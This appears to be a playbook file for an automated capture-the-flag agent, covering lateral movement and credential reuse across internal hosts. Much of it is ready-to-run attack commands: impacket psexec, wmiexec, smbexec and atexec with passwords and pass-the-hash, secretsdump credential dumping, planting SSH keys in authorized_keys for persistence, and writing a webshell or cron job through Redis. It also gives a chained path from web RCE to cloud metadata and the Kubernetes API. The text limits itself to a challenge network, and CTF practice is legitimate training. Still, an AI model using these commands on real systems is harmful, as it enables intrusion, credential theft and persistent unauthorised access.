---
id: intranet/lateral-movement
title: Lateral Movement & Credential Reuse
domain: intranet
tags: [lateral, movement, psexec, wmiexec, winrm, ssh, smb, credential-reuse, spray, impacket, tunnel]
triggers: [lateral, move, pivot, reuse, password, ssh-key, psexec, wmi, winrm, smb, another host, internal]
summary: Reuse recovered credentials/keys/tokens to move across internal hosts via SSH, SMB/impacket, WinRM, and database services.
---
# Lateral Movement & Credential Reuse

## 1. Inventory Credentials & Reachability
- Collect all discovered creds: passwords, NTLM hashes, SSH keys, API tokens, DB creds, cloud creds, cookies, SSH agent sockets.
- Record each credential with source (`episodes.log:L<n>`) and scope in `facts.jsonl`; avoid blind spraying across many hosts (lockout risk).
- Build a target matrix: host -> open ports -> known creds -> tested? Keep it updated in `facts.jsonl`.

## 2. SSH Lateral Movement
```bash
ssh -i artifacts/id_rsa user@<host> 'id; hostname; cat /flag* 2>/dev/null'
ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null user@<host>
```
- Reuse keys found in `~/.ssh`, `/root/.ssh`, home dirs, configs, or mounted secrets.
- Check `authorized_keys` writable -> add our key for persistence; check agent forwarding (`SSH_AUTH_SOCK`).
- Use `ssh -D` / `ssh -L` to pivot deeper (see `intranet/pivot-triage`).
- Try password reuse from `episodes.log`/`facts.jsonl` against other hosts only with small, controlled attempts.

## 3. SMB / Windows Lateral (impacket)
```bash
# password
impacket-psexec <domain>/<user>:<pass>@<host> "cmd /c whoami"
impacket-wmiexec <domain>/<user>:<pass>@<host> "cmd /c type C:\flag.txt"
impacket-smbexec <domain>/<user>:<pass>@<host>
impacket-atexec <domain>/<user>:<pass>@<host> "cmd /c whoami"
# pass-the-hash
impacket-wmiexec <domain>/<user>@<host> -hashes :<nthash> "cmd /c whoami"
```
- WinRM (5985/5986): `impacket-wmiexec` uses DCOM; for WinRM use `evil-winrm` if installed, or Python `winrm`/`requests` (check availability), or `powershell Enter-PSSession` from a Windows host.
- Copy files via `impacket-smbclient` (`use C$`, `get`/`put`) or `smbclient` if installed.
- If admin creds: dump local secrets (`impacket-secretsdump <domain>/<user>:<pass>@<host>`) to get more hashes and pivot further.

## 4. Database / Service Lateral Movement
- Reuse DB creds across hosts (`psql`, `mysql`, `redis-cli`); check `redis-cli -h <host> config set dir /var/www/html` + write webshell/cron/authorized_keys if permitted.
- Check services running with same credentials (PostgreSQL trust, MySQL root, Mongo no-auth, Elasticsearch).
- If a service allows command execution (e.g., Jenkins script console, Redis RDB write, Docker API), execute `id`/`cat /flag`.

## 5. Multi-Stage Chains
- Common chain: Web RCE -> internal config creds -> SSH to app host -> DB creds -> DB host -> cloud metadata -> K8s API -> flag.
- At every hop: enumerate local files, env, processes, mounted secrets, and network interfaces; record new subnets/hosts.
- Re-check `HANDOFF_latest.md` and `facts.jsonl` before moving: avoid re-testing dead ends.

## 6. Evidence & Flag Capture
- Save each successful lateral command and output path in `episodes.log`/`facts.jsonl`; flag may be on the final host only.
- Check `C:\Users\*\Desktop\flag*`, `/root/flag*`, `/home/*/flag*`, `/var/www/*`, DB tables, and environment.

## Pitfalls
- Respect scope: only move to hosts in the challenge network; don't scan external internet.
- Password spraying can lock accounts; limit attempts to discovered usernames and 1-2 guesses.
- Impacket scripts live in `/opt/venv/bin/` (PATH includes `/opt/venv/bin` in Dockerfile; if not, call `/opt/venv/bin/impacket-*`).
